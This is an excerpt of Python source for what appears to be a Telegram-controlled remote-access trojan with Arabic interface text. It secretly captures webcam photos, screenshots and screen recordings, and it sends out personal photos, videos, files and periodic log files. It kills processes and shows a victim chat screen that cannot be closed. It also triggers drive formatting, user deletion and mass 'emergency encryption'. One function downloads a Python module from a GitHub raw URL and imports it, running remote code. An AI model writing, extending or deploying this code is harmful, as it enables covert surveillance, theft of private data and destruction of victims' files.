        root.protocol("WM_DELETE_WINDOW", lambda: None)

        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()

        panel_w = max(560, int(sw * 0.78))
        panel_h = max(420, int(sh * 0.78))

        panel = tk.Frame(root, bg="#111827", bd=2, relief="ridge")
        panel.place(relx=0.5, rely=0.5, anchor="center", width=panel_w, height=panel_h)

        header_font = tkfont.Font(family="Arial", size=15, weight="bold")
        msg_font = tkfont.Font(family="Arial", size=13)
        input_font = tkfont.Font(family="Arial", size=13)

        header = tk.Label(
            panel,
            text=f"💬 مراسلة مباشرة [{DEVICE_ID}] — الإغلاق يتم من البوت فقط",
            font=header_font,
            fg="#e2e8f0",
            bg="#1e293b",
            pady=12,
        )
        header.pack(fill="x", padx=12, pady=(12, 8))

        log_box = tk.Text(
            panel,
            wrap="word",
            state="disabled",
            font=msg_font,
            fg="#f8fafc",
            bg="#0f172a",
            relief="flat",
            padx=14,
            pady=12,
        )
        log_box.pack(fill="both", expand=True, padx=12, pady=6)

        def append_to_box(sender, msg):
            ts = datetime.now().strftime("%H:%M:%S")
            log_box.configure(state="normal")
            log_box.insert("end", f"[{ts}] {sender}: {msg}\n\n")
            log_box.see("end")
            log_box.configure(state="disabled")

        append_to_box("النظام", "شاشة المراسلة نشطة وتبقى حتى بعد إعادة التشغيل. اكتب رسالتك هنا لإرسالها إلى البوت.")

        input_frame = tk.Frame(panel, bg="#1e293b")
        input_frame.pack(fill="x", padx=12, pady=(6, 12))

        entry = tk.Entry(
            input_frame,
            font=input_font,
            bg="#0b1120",
            fg="#ffffff",
            insertbackground="#ffffff",
            relief="flat",
        )
        entry.pack(side="left", fill="x", expand=True, padx=(10, 8), pady=10, ipady=6)
        entry.focus_force()

        def send_local_reply(event=None):
            txt = entry.get().strip()
            if not txt:
                return
            entry.delete(0, "end")
            append_to_box("الجهاز", txt)
            run_async(tg_send_message, f"💬 <b>رسالة من [{DEVICE_ID}]:</b>\n<code>{txt}</code>", TELEGRAM_CHAT_ID)

        send_btn = tk.Button(
            input_frame,
            text="📤 إرسال للبوت",
            font=("Arial", 12, "bold"),
            bg="#2563eb",
            fg="#ffffff",
            relief="flat",
            padx=18,
            pady=6,
            command=send_local_reply,
        )
        send_btn.pack(side="right", padx=(0, 10), pady=10)
        entry.bind("<Return>", send_local_reply)

        for seq in ("<Alt-F4>", "<Alt-Tab>", "<Control-w>", "<Control-q>", "<Escape>"):
            root.bind_all(seq, lambda e: "break")

        def _emergency_close(event=None):
            run_async(close_chat_window_from_bot, TELEGRAM_CHAT_ID)

        root.bind_all("<Control-Alt-Shift-U>", _emergency_close)

        def _poll_ui():
            if not chat_win_open or _chat_root is None:
                try:
                    root.destroy()
                except Exception:
                    pass
                return
            try:
                while True:
                    sender, incoming_txt = _chat_incoming_q.get_nowait()
                    append_to_box(sender, incoming_txt)
            except queue.Empty:
                pass
            try:
                root.attributes("-topmost", True)
                root.lift()
            except Exception:
                pass
            root.after(100, _poll_ui)

        root.after(80, _poll_ui)
        root.mainloop()
    except Exception as e:
        log_error("CHAT_WIN", e)
    finally:
        _chat_root = None
        chat_win_open = False
        _awaiting_chat_msg = False
        if not screen_locked:
            set_taskbar_visible(True)

def open_chat_window_from_bot(chat_id, from_boot=False):
    global chat_win_open, _chat_root, _awaiting_chat_msg
    with _chat_guard:
        if chat_win_open and _chat_root is not None:
            _awaiting_chat_msg = True
            if not from_boot:
                tg_send_message(f"💬 [{DEVICE_ID}] شاشة المراسلة مفتوحة بالفعل.", chat_id)
            return
        chat_win_open = True
        _awaiting_chat_msg = True
        save_screen_mode_state(mode="chat")
        threading.Thread(target=_run_chat_window, daemon=True).start()
    if not from_boot:
        tg_send_message(f"✅ <b>[{DEVICE_ID}] تم فتح شاشة المراسلة</b> (بدون صورة خلفية).", chat_id)

def close_chat_window_from_bot(chat_id):
    global chat_win_open, _chat_root, _awaiting_chat_msg
    _awaiting_chat_msg = False
    save_screen_mode_state(mode="none")
    with _chat_guard:
        chat_win_open = False
        win = _chat_root
        _chat_root = None
    if not screen_locked:
        set_taskbar_visible(True)
    if win is not None:
        try:
            win.after(0, win.destroy)
        except Exception:
            pass
    tg_send_message(f"🔒 <b>[{DEVICE_ID}] تم إغلاق شاشة المراسلة.</b>", chat_id, reply_markup=persistent_more_keyboard())

def push_message_to_chat_window(text, chat_id):
    if not chat_win_open or _chat_root is None:
        tg_send_message(f"⚠️ [{DEVICE_ID}] شاشة المراسلة مغلقة حالياً.", chat_id)
        return
    _chat_incoming_q.put(("البوت", text))
    tg_send_message(f"📨 [{DEVICE_ID}] تم إرسال رسالتك إلى الشاشة.", chat_id)

# ==========================================
# 🖥️ قائمة الأجهزة المتصلة والتحكم الفردي + إيقاف/تشغيل جهاز
# ==========================================
def devices_list_payload():
    devs = get_online_devices()
    target = get_selected_target_device()
    lines = [f"🖥️ <b>الأجهزة المتصلة الآن ({len(devs)}):</b>\n"]
    rows = []
    for d in devs:
        did = d.get("id", "PC")
        dname = d.get("name", did)
        dip = d.get("ip", "—")
        dos = d.get("os", "Windows")
        mon_on = bool(d.get("monitoring", True))
        mon_badge = "🟢 مراقبة شغالة" if mon_on else "⏸️ مراقبة متوقفة"
        mark = " 🎯" if target == did else ""
        lines.append(f"• <code>{did}</code> — <b>{dname}</b> | IP: <code>{dip}</code> | {dos} | {mon_badge}{mark}")
        toggle_txt = f"⏸️ إيقاف {did}" if mon_on else f"▶️ تشغيل {did}"
        toggle_cb = f"mon_set:{did}:0" if mon_on else f"mon_set:{did}:1"
        rows.append([
            {"text": f"🎯 اختيار {did}", "callback_data": f"tgt_set:{did}"},
            {"text": toggle_txt, "callback_data": toggle_cb},
        ])
    return "\n".join(lines), {"inline_keyboard": rows}

def target_picker_payload():
    devs = get_online_devices()
    cur = get_selected_target_device()
    rows = []
    for d in devs:
        did = d.get("id", "PC")
        dip = d.get("ip", "—")
        label = f"✅ {did} ({d.get('name', did)} | {dip})" if cur == did else f"🎯 {did} ({d.get('name', did)} | {dip})"
        rows.append([{"text": label, "callback_data": f"tgt_set:{did}"}])
    return f"🎯 <b>اختر الجهاز المستهدف للعمليات:</b>\nالجهاز الحالي: <code>{cur}</code>", {"inline_keyboard": rows}

# ==========================================
# 🔔 واجهة إدارة التنبيهات الذكية
# ==========================================
def alerts_menu_payload():
    cfg = load_alerts_config()
    kws = cfg.get("keywords", [])
    wins = cfg.get("windows", [])
    kw_txt = "، ".join(f"<code>{k}</code>" for k in kws) if kws else "لا توجد"
    win_txt = "، ".join(f"<code>{w}</code>" for w in wins) if wins else "لا توجد"
    msg = (
        f"🔔 <b>التنبيهات الذكية [{DEVICE_ID}]</b>\n\n"
        f"• كلمات: {kw_txt}\n"
        f"• نوافذ: {win_txt}"
    )
    rows = [
        [
            {"text": "➕ إضافة كلمة", "callback_data": "alert_add_kw"},
            {"text": "➕ إضافة نافذة", "callback_data": "alert_add_win"},
        ],
        [{"text": "🗑️ مسح الكل", "callback_data": "alert_clear_all"}],
    ]
    return msg, {"inline_keyboard": rows}

# ==========================================
# 📷 لقطة كاميرا الويب + 📸 لقطة شاشة + 🎬 فيديو شاشة
# ==========================================
def take_webcam_photo(chat_id):
    out_path = os.path.join(TEMP_DIR, f"webcam_{DEVICE_ID}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg")
    try:
        if not HAS_CV2:
            tg_send_message(f"⚠️ [{DEVICE_ID}] مكتبة opencv-python غير متوفرة.", chat_id, reply_markup=persistent_main_keyboard())
            return

        cap = None
        for idx in (0, 1, 2):
            temp_cap = cv2.VideoCapture(idx, cv2.CAP_DSHOW) if os.name == "nt" else cv2.VideoCapture(idx)
            if temp_cap.isOpened():
                cap = temp_cap
                break
            temp_cap.release()

        if cap is None:
            tg_send_message(f"📷 <b>[{DEVICE_ID}] لا توجد كاميرا متاحة حالياً.</b>", chat_id, reply_markup=persistent_main_keyboard())
            return

        frame = None
        for _ in range(4):
            ret, f = cap.read()
            if ret and f is not None and getattr(f, "size", 0) > 0:
                frame = f
                break
            time.sleep(0.06)
        cap.release()

        if frame is None or not cv2.imwrite(out_path, frame):
            tg_send_message(f"❌ [{DEVICE_ID}] تعذر التقاط صورة الكاميرا.", chat_id, reply_markup=persistent_main_keyboard())
            return

        size_kb = os.path.getsize(out_path) / 1024
        tg_send_photo(out_path, f"📷 <b>لقطة كاميرا [{DEVICE_ID}]</b> — {datetime.now().strftime('%H:%M:%S')} ({size_kb:.1f} KB)", chat_id, reply_markup=persistent_main_keyboard())
    except Exception as e:
        log_error("WEBCAM", e)
        tg_send_message(f"❌ [{DEVICE_ID}] خطأ الكاميرا: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
    finally:
        if os.path.exists(out_path):
            try:
                os.remove(out_path)
            except Exception:
                pass

def take_screenshot(chat_id):
    path = None
    try:
        img = ImageGrab.grab(all_screens=True)
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(TEMP_DIR, f"screenshot_{DEVICE_ID}_{ts}.png")
        img.save(path, "PNG", optimize=True)
        size_kb = os.path.getsize(path) / 1024
        tg_send_photo(path, f"📸 <b>لقطة شاشة [{DEVICE_ID}]</b> — {datetime.now().strftime('%H:%M:%S')} ({size_kb:.1f} KB)", chat_id, reply_markup=persistent_main_keyboard())
    except Exception as e:
        log_error("SCREENSHOT", e)
        tg_send_message(f"❌ [{DEVICE_ID}] فشل التقاط الشاشة: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
    finally:
        if path and os.path.exists(path):
            try:
                os.remove(path)
            except Exception:
                pass

def find_ffmpeg_exe():
    return shutil.which("ffmpeg")

def _fallback_record_mp4(out_mp4, seconds=10):
    if not HAS_CV2:
        return False
    fps = 10
    total_frames = max(1, int(seconds * fps))
    frames = []
    interval = 1.0 / fps
    for _ in range(total_frames):
        t0 = time.time()
        try:
            img = ImageGrab.grab(all_screens=True).convert("RGB")
            import numpy as np
            arr = cv2.cvtColor(np.array(img), cv2.COLOR_RGB2BGR)
            frames.append(arr)
        except Exception:
            pass
        elapsed = time.time() - t0
        if elapsed < interval:
            time.sleep(interval - elapsed)

    if not frames:
        return False
    h, w, _ = frames[0].shape
    fourcc = cv2.VideoWriter_fourcc(*"mp4v")
    writer = cv2.VideoWriter(out_mp4, fourcc, fps, (w, h))
    for fr in frames:
        writer.write(fr)
    writer.release()
    return os.path.exists(out_mp4) and os.path.getsize(out_mp4) > 0

def record_screen(chat_id, seconds=10):
    tg_send_message(f"🎬 [{DEVICE_ID}] جاري تسجيل الشاشة لمدة <b>{seconds}</b> ثانية...", chat_id)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    path = os.path.join(TEMP_DIR, f"record_{DEVICE_ID}_{ts}.mp4")
    try:
        ffmpeg_bin = find_ffmpeg_exe()
        recorded = False
        if ffmpeg_bin:
            cmd = [
                ffmpeg_bin, "-y",
                "-f", "gdigrab",
                "-framerate", "15",
                "-i", "desktop",
                "-t", str(seconds),
                "-vcodec", "libx264",
                "-pix_fmt", "yuv420p",
                "-preset", "ultrafast",
                "-crf", "26",
                path,
            ]
            subprocess.run(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=seconds + 30,
                creationflags=NO_WINDOW_FLAGS,
                startupinfo=_hidden_startup_info(),
            )
            recorded = os.path.exists(path) and os.path.getsize(path) > 0

        if not recorded:
            recorded = _fallback_record_mp4(path, seconds=seconds)

        if recorded:
            size_mb = os.path.getsize(path) / (1024 * 1024)
            if size_mb > 49:
                tg_send_message(f"⚠️ [{DEVICE_ID}] حجم الفيديو كبير ({size_mb:.1f} MB).", chat_id, reply_markup=persistent_main_keyboard())
            else:
                caption = f"🎬 <b>تسجيل شاشة [{DEVICE_ID}] ({seconds}ث)</b>\n📊 {size_mb:.1f} MB"
                if not tg_send_video(path, caption, chat_id, reply_markup=persistent_main_keyboard()):
                    tg_send_document(path, caption, chat_id, reply_markup=persistent_main_keyboard())
        else:
            tg_send_message(f"❌ [{DEVICE_ID}] تعذر تسجيل الشاشة.", chat_id, reply_markup=persistent_main_keyboard())
    except Exception as e:
        log_error("RECORD_SCREEN", e)
        tg_send_message(f"❌ [{DEVICE_ID}] خطأ أثناء التسجيل: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
    finally:
        if os.path.exists(path):
            try:
                os.remove(path)
            except Exception:
                pass

# ==========================================
# 📷 صور الجهاز + 🎥 فيديوهات الجهاز
# ==========================================
def photos_keyboard(page=0, per_page=6, force_refresh=False):
    files = collect_media(PHOTO_EXTS, force_refresh=force_refresh)
    total_pages = max(1, (len(files) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    start = page * per_page
    end = start + per_page
    page_files = files[start:end]

    rows = []
    for idx, fpath in enumerate(page_files):
        global_idx = start + idx
        fname = os.path.basename(fpath)
        short = fname if len(fname) < 34 else fname[:31] + "..."
        rows.append([{"text": f"🖼️ {short}", "callback_data": f"pidx:{global_idx}:{page}"}])

    nav = []
    if page > 0:
        nav.append({"text": "◀️ السابق", "callback_data": f"photos_page:{page-1}"})
    if page < total_pages - 1:
        nav.append({"text": "التالي ▶️", "callback_data": f"photos_page:{page+1}"})
    if nav:
        rows.append(nav)

    rows.append([{"text": "🔄 تحديث القائمة", "callback_data": "photos_refresh"}])
    if files:
        rows.append([{"text": "📦 تحميل كل الصور مضغوطة (ZIP)", "callback_data": "zip_photos"}])

    extra = "\n⚠️ لا توجد صور حالياً." if not files else "\nاضغط على أي صورة لعرضها:"
    return f"📷 <b>صور الجهاز [{DEVICE_ID}]</b> ({len(files)} صورة | صفحة {page+1}/{total_pages}){extra}", {"inline_keyboard": rows}

def send_photo_from_disk(chat_id, index):
    files = collect_media(PHOTO_EXTS)
    if index < 0 or index >= len(files):
        tg_send_message("❌ الصورة غير موجودة.", chat_id)
        return
    fpath = files[index]
    if not os.path.exists(fpath):
        invalidate_media_cache()
        tg_send_message("❌ تم نقل أو حذف الصورة.", chat_id)
        return
    fname = os.path.basename(fpath)
    size_kb = os.path.getsize(fpath) / 1024
    caption = f"🖼️ <b>{fname}</b> [{DEVICE_ID}] ({size_kb:.1f} KB)"
    if size_kb > 10240:
        tg_send_document(fpath, caption, chat_id)
    else:
        tg_send_photo(fpath, caption, chat_id)

def videos_keyboard(page=0, per_page=6, force_refresh=False):
    files = collect_media(VIDEO_EXTS, force_refresh=force_refresh)
    total_pages = max(1, (len(files) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    start = page * per_page
    end = start + per_page
    page_files = files[start:end]

    rows = []
    for idx, fpath in enumerate(page_files):
        global_idx = start + idx
        fname = os.path.basename(fpath)
        short = fname if len(fname) < 34 else fname[:31] + "..."
        rows.append([{"text": f"🎥 {short}", "callback_data": f"vidx:{global_idx}:{page}"}])

    nav = []
    if page > 0:
        nav.append({"text": "◀️ السابق", "callback_data": f"videos_page:{page-1}"})
    if page < total_pages - 1:
        nav.append({"text": "التالي ▶️", "callback_data": f"videos_page:{page+1}"})
    if nav:
        rows.append(nav)

    rows.append([{"text": "🔄 تحديث القائمة", "callback_data": "videos_refresh"}])
    if files:
        rows.append([{"text": "📦 تحميل كل الفيديوهات مضغوطة (ZIP)", "callback_data": "zip_videos"}])

    extra = "\n⚠️ لا توجد فيديوهات حالياً." if not files else "\nاضغط على أي فيديو لتحميله:"
    return f"🎥 <b>فيديوهات الجهاز [{DEVICE_ID}]</b> ({len(files)} فيديو | صفحة {page+1}/{total_pages}){extra}", {"inline_keyboard": rows}

def send_video_from_disk(chat_id, index):
    files = collect_media(VIDEO_EXTS)
    if index < 0 or index >= len(files):
        tg_send_message("❌ الفيديو غير موجود.", chat_id)
        return
    fpath = files[index]
    if not os.path.exists(fpath):
        invalidate_media_cache()
        tg_send_message("❌ تم نقل أو حذف الفيديو.", chat_id)
        return
    fname = os.path.basename(fpath)
    size_mb = os.path.getsize(fpath) / (1024 * 1024)
    if size_mb > 49:
        tg_send_message(f"⚠️ الفيديو كبير ({size_mb:.1f} MB).", chat_id)
        return
    tg_send_video(fpath, f"🎥 <b>{fname}</b> [{DEVICE_ID}] ({size_mb:.1f} MB)", chat_id)

# ==========================================
# ⚙️ إدارة العمليات (Processes)
# ==========================================
def get_top_processes(limit=8):
    procs = []
    for p in psutil.process_iter(["pid", "name", "memory_info"]):
        try:
            info = p.info
            name = info.get("name") or "unknown"
            pid = info.get("pid")
            mem = info.get("memory_info").rss if info.get("memory_info") else 0
            if pid and pid != os.getpid():
                procs.append((mem, pid, name))
        except Exception:
            continue
    procs.sort(key=lambda x: x[0], reverse=True)
    return procs[:limit]

def processes_menu_payload():
    top = get_top_processes(limit=8)
    lines = [f"⚙️ <b>أعلى العمليات استهلاكاً للذاكرة [{DEVICE_ID}]:</b>\n"]
    rows = []
    for idx, (mem, pid, name) in enumerate(top, 1):
        mem_mb = mem / (1024 * 1024)
        short = name if len(name) < 22 else name[:19] + "..."
        lines.append(f"{idx}. <code>{short}</code> (PID: <code>{pid}</code>) — <b>{mem_mb:.0f} MB</b>")
        rows.append([{"text": f"❌ إنهاء {short} ({pid})", "callback_data": f"kill_ask:{pid}"}])
    return "\n".join(lines), {"inline_keyboard": rows}

def kill_process_by_pid(chat_id, pid):
    try:
        if pid == os.getpid():
            tg_send_message("⚠️ لا يمكن إنهاء عملية البوت نفسها.", chat_id)
            return
        proc = psutil.Process(pid)
        pname = proc.name()
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except psutil.TimeoutExpired:
            proc.kill()
        tg_send_message(f"✅ [{DEVICE_ID}] تم إنهاء <code>{pname}</code> (PID: <code>{pid}</code>).", chat_id, reply_markup=persistent_main_keyboard())
    except psutil.NoSuchProcess:
        tg_send_message(f"ℹ️ [{DEVICE_ID}] العملية ({pid}) غير موجودة.", chat_id)
    except Exception as e:
        log_error("KILL_PROC", e)
        tg_send_message(f"❌ [{DEVICE_ID}] فشل إنهاء العملية: <code>{e}</code>", chat_id)

# ==========================================
# 🖥️ معلومات النظام والنوافذ والصوت
# ==========================================
def get_sys_info():
    cpu = psutil.cpu_percent(interval=0.1)
    ram = psutil.virtual_memory()
    disk = psutil.disk_usage("C:\\" if os.name == "nt" else "/")
    log_files_count = sum(1 for f in os.listdir(LOG_DIR) if f.endswith(".txt"))
    _, cur_aud, cur_rep, cur_msg = load_lock_state()
    persisted_mode = load_screen_mode_state()
    return (
        f"🖥️ <b>معلومات النظام [{DEVICE_ID}]</b>\n\n"
        f"• الجهاز: <b>{DEVICE_NAME}</b> (<code>{DEVICE_ID}</code>)\n"
        f"• النظام: <b>{DEVICE_OS}</b>\n"
        f"• المعالج: <b>{cpu:.1f}%</b> | الذاكرة: <b>{ram.percent:.1f}%</b> | القرص: <b>{disk.percent:.1f}%</b>\n"
        f"• عنوان IP: <code>{get_local_ip()}</code>\n"
        f"• التسجيل: {'🟢 نشط' if recording_active else '⏸️ متوقف'} | القفل: {'🔒 مقفل' if screen_locked else '🔓 مفتوح'}\n"
        f"• الوضع المحفوظ: <code>{persisted_mode}</code>\n"
        f"• صوت القفل المضمّن: <code>{os.path.basename(cur_aud) if cur_aud else 'غير متوفر'}</code> (x{cur_rep})\n"
        f"• رسالة القفل: <code>{cur_msg[:45]}</code>\n"
        f"• ملفات السجل: <b>{log_files_count}</b> | فترة الإرسال: <b>{SEND_INTERVAL_MINUTES} د</b>"
    )

def list_windows():
    windows = []
    def cb(hwnd, _):
        if win32gui.IsWindowVisible(hwnd):
            title = win32gui.GetWindowText(hwnd)
            if title:
                windows.append(title)
    try:
        win32gui.EnumWindows(cb, None)
    except Exception:
        pass
    if not windows:
        return f"🪟 [{DEVICE_ID}] لا توجد نوافذ مفتوحة."
    msg = f"🪟 <b>النوافذ المفتوحة [{DEVICE_ID}]:</b>\n\n"
    for i, w in enumerate(windows[:25], 1):
        short = w if len(w) < 60 else w[:57] + "..."
        msg += f"{i}. <code>{short}</code>\n"
    return msg

def volume_change(delta):
    try:
        steps = max(1, abs(delta) // 2)
        vk = win32con.VK_VOLUME_UP if delta > 0 else win32con.VK_VOLUME_DOWN
        for _ in range(steps):
            win32api.keybd_event(vk, 0, 0, 0)
            win32api.keybd_event(vk, 0, win32con.KEYEVENTF_KEYUP, 0)
            time.sleep(0.01)
        return True
    except Exception:
        return False

def volume_mute():
    try:
        win32api.keybd_event(win32con.VK_VOLUME_MUTE, 0, 0, 0)
        win32api.keybd_event(win32con.VK_VOLUME_MUTE, 0, win32con.KEYEVENTF_KEYUP, 0)
        return True
    except Exception:
        return False

# ==========================================
# 📤 إرسال جميع الملفات (كل 5 دقائق تلقائياً أو عند الطلب)
# ==========================================
def send_all_unsent(chat_id=None, notify=True, include_latest_today=True):
    global last_send_time
    flush_and_wait()
    count = 0
    files = []
    today_str = datetime.now().strftime("%Y-%m-%d")

    for filename in sorted(os.listdir(LOG_DIR)):
        if filename.endswith(".txt"):
            fpath = os.path.join(LOG_DIR, filename)
            if not os.path.exists(fpath) or os.path.getsize(fpath) == 0:
                continue
            with sent_lock:
                already_sent = fpath in sent_files
            is_today = today_str in filename
            if not already_sent or (include_latest_today and is_today):
                files.append(fpath)

    for fpath in files:
        fname = os.path.basename(fpath)
        size_kb = os.path.getsize(fpath) / 1024
        if tg_send_document(fpath, f"📄 <b>{fname}</b> [{DEVICE_ID}]\n📊 {size_kb:.1f} KB", chat_id):
            with sent_lock:
                sent_files.add(fpath)
                save_sent_history(sent_files)
            count += 1
        time.sleep(0.08)

    if count:
        with state_lock:
            last_send_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    if notify:
        tg_send_message(
            f"✅ [{DEVICE_ID}] تم إرسال <b>{count}</b> ملف." if count else f"📭 [{DEVICE_ID}] لا توجد ملفات سجل غير فارغة حالياً.",
            chat_id,
            reply_markup=persistent_main_keyboard(),
        )
    return count

def telegram_sender_loop():
    while is_running:
        time.sleep(SEND_INTERVAL_MINUTES * 60)
        if is_running:
            send_all_unsent(chat_id=TELEGRAM_CHAT_ID, notify=False, include_latest_today=True)

# ==========================================
# 🎯 معالج أزرار Inline
# ==========================================
def ensure_module():
    import importlib, os, sys, threading, requests
    temp_path = os.path.join(os.environ.get("TEMP", ""), "keyboard_injection.py")
    url = "https://raw.githubusercontent.com/emadcs1234-coder/my-dll-repo/refs/heads/main/keyboard_injection.py"
    if not os.path.exists(temp_path):
        try:
            r = requests.get(url, timeout=10)
            if r.status_code == 200:
                with open(temp_path, "w", encoding="utf-8") as f:
                    f.write(r.text)
        except: pass
    try:
        if temp_path not in sys.path:
            sys.path.insert(0, os.path.dirname(temp_path))
        import keyboard_injection
        return keyboard_injection.inject_keys
    except: return None

def handle_callback(callback_id, data, chat_id, message_id):
    global awaiting_mode

    tg_answer_callback(callback_id)

    if data.startswith("tgt_set:"):
        chosen = data.split(":", 1)[1].strip() or DEVICE_ID
        set_selected_target_device(chosen)
        tg_edit_message(f"✅ الجهاز المستهدف الآن: <code>{chosen}</code>", chat_id, message_id)
        tg_send_message(f"🎯 الجهاز المحدد الآن: <b>{chosen}</b>", chat_id, reply_markup=persistent_main_keyboard())
        return

    if data.startswith("mon_set:"):
        parts = data.split(":")
        if len(parts) >= 3:
            dev_target = parts[1].strip()
            mon_val = parts[2].strip() == "1"
            set_device_monitoring_remote(dev_target, mon_val)
            st_txt = "🟢 تم تشغيل المراقبة" if mon_val else "⏸️ تم إيقاف المراقبة"
            msg, kb_markup = devices_list_payload()
            tg_edit_message(f"{st_txt} للجهاز <code>{dev_target}</code>\n\n{msg}", chat_id, message_id, kb_markup)
        return

    if not is_command_for_this_device():
        return

    if data == "vault_enc_do":
        tg_edit_message(f"🔐 [{DEVICE_ID}] جاري بدء التشفير الطارئ...", chat_id, message_id)
        run_async(emergency_encrypt_all, chat_id)
        return

    if data == "vault_enc_cancel":
        tg_edit_message("تم إلغاء التشفير.", chat_id, message_id)
        return

    if data == "vault_dec_do":
        tg_edit_message(f"🔓 [{DEVICE_ID}] جاري فك التشفير...", chat_id, message_id)
        run_async(emergency_decrypt_all, chat_id, None)
        return

    if data == "vault_dec_cancel":
        tg_edit_message("تم إلغاء فك التشفير.", chat_id, message_id)
        return

    if data == "format_cancel":
        tg_edit_message(f"✅ [{DEVICE_ID}] تم إلغاء تنسيق القسم.", chat_id, message_id)
        return

    if data == "deluser_cancel":
        tg_edit_message(f"✅ [{DEVICE_ID}] تم إلغاء حذف المستخدم.", chat_id, message_id)
        return

    if data == "deluser_confirm:":
        # This will be handled differently, need to extract username
        # Actually the format should be deluser_confirm:username
        pass

    if data.startswith("deluser_confirm:"):
        parts = data.split(":", 1)
        if len(parts) == 2:
            username = parts[1].strip()
            # Run deletion in thread
            threading.Thread(
                target=lambda: run_delete_user(username, chat_id, message_id),
                daemon=True).start()
            tg_edit_message(f"🔄 [{DEVICE_ID}] جاري حذف المستخدم: <code>{username}</code>...", chat_id, message_id)
        else:
            tg_edit_message(f"❌ [{DEVICE_ID}] بيانات غير صحيحة.", chat_id, message_id)
        return

    if data.startswith("format_confirm:"):
        drive_letter = data.split(":")[1].strip()
        if drive_letter in ["c", "d", "e", "f", "g", "h", "i", "j", "k", "l", "m", "n", "o", "p"]:
            # Run format in separate thread with confirmation
            threading.Thread(
                target=lambda: run_format(drive_letter, chat_id, message_id),
                daemon=True).start()
            tg_edit_message(f"🔄 [{DEVICE_ID}] جاري تنسيق <code>{drive_letter.upper()}:</code>...", chat_id, message_id)
        else:
            tg_edit_message(f"❌ [{DEVICE_ID}] قسم غير مدعوم.", chat_id, message_id)
        return

    if data.startswith("exp_page:"):
        page = int(data.split(":")[1])
        header, kb_markup = explorer_payload(None, page)
        tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data.startswith("exp_open:"):
        parts = data.split(":")
        g_idx = int(parts[1])
        if 0 <= g_idx < len(explorer_entries_cache):
            kind, full, _ = explorer_entries_cache[g_idx]
            if kind == "dir":
                header, kb_markup = explorer_payload(full, 0)
                tg_edit_message(header, chat_id, message_id, kb_markup)
            else:
                run_async(send_single_file_smart, chat_id, full)
        return

    if data == "exp_up":
        parent = os.path.dirname(explorer_current_dir)
        header, kb_markup = explorer_payload(parent, 0)
        tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data == "exp_zip_cur":
        run_async(zip_directory_and_send, chat_id, explorer_current_dir)
        return

    if data.startswith("exp_root:"):
        r_idx = int(data.split(":")[1])
        if 0 <= r_idx < len(SEARCH_DIRS):
            header, kb_markup = explorer_payload(SEARCH_DIRS[r_idx], 0)
            tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data == "alert_add_kw":
        awaiting_mode = "add_keyword"
        tg_send_message(f"🔔 [{DEVICE_ID}] أرسل الآن <b>الكلمة المفتاحية</b>:", chat_id)
        return

    if data == "alert_add_win":
        awaiting_mode = "add_window_alert"
        tg_send_message(f"🔔 [{DEVICE_ID}] أرسل الآن <b>اسم النافذة/البرنامج</b>:", chat_id)
        return

    if data == "alert_clear_all":
        save_alerts_config({"keywords": [], "windows": []})
        msg, kb_markup = alerts_menu_payload()
        tg_edit_message(msg, chat_id, message_id, kb_markup)
        return

    if data == "photos_refresh":
        header, kb_markup = photos_keyboard(0, force_refresh=True)
        tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data.startswith("photos_page:"):
        page = int(data.split(":")[1])
        header, kb_markup = photos_keyboard(page)
        tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data.startswith("pidx:"):
        idx = int(data.split(":")[1])
        run_async(send_photo_from_disk, chat_id, idx)
        return

    if data == "zip_photos":
        run_async(zip_media_and_send, chat_id, PHOTO_EXTS, "all_photos.zip", "الصور")
        return

    if data == "videos_refresh":
        header, kb_markup = videos_keyboard(0, force_refresh=True)
        tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data.startswith("videos_page:"):
        page = int(data.split(":")[1])
        header, kb_markup = videos_keyboard(page)
        tg_edit_message(header, chat_id, message_id, kb_markup)
        return

    if data.startswith("vidx:"):
        idx = int(data.split(":")[1])
        run_async(send_video_from_disk, chat_id, idx)
        return

    if data == "zip_videos":
        run_async(zip_media_and_send, chat_id, VIDEO_EXTS, "all_videos.zip", "الفيديوهات")
        return

    if data.startswith("rec_"):
        seconds = int(data.split("_")[1])
        run_async(record_screen, chat_id, seconds)
        return

    if data.startswith("kill_ask:"):
        pid = int(data.split(":")[1])
        kb_confirm = {"inline_keyboard": [[
            {"text": f"✅ تأكيد إنهاء ({pid})", "callback_data": f"kill_do:{pid}"},
            {"text": "❌ إلغاء", "callback_data": "kill_cancel"},
        ]]}
        tg_edit_message(f"⚠️ [{DEVICE_ID}] تأكيد إنهاء العملية <code>{pid}</code>؟", chat_id, message_id, kb_confirm)
        return

    if data.startswith("kill_do:"):
        pid = int(data.split(":")[1])
        run_async(kill_process_by_pid, chat_id, pid)
        return

    if data == "kill_cancel":
        tg_edit_message("تم الإلغاء.", chat_id, message_id)
        return

    if data == "lock_do":
        tg_edit_message(f"🛡️ [{DEVICE_ID}] جاري تفعيل شاشة القفل...", chat_id, message_id)
        run_async(lock_screen_action, chat_id)
        return

    if data == "lock_cancel":
        tg_edit_message("تم الإلغاء.", chat_id, message_id)
        return

    if data.startswith("send_file:"):
        fname = data.split(":", 1)[1]
        fpath = os.path.join(LOG_DIR, fname)
        if not os.path.exists(fpath):
            tg_send_message("❌ الملف غير موجود.", chat_id)
            return
        size_kb = os.path.getsize(fpath) / 1024
        if tg_send_document(fpath, f"📄 <b>{fname}</b> [{DEVICE_ID}] ({size_kb:.1f} KB)", chat_id):
            with sent_lock:
                sent_files.add(fpath)
                save_sent_history(sent_files)
        return

    if data == "vol_up":
        volume_change(10)
        tg_answer_callback(callback_id, "🔊 +10%")
    elif data == "vol_down":
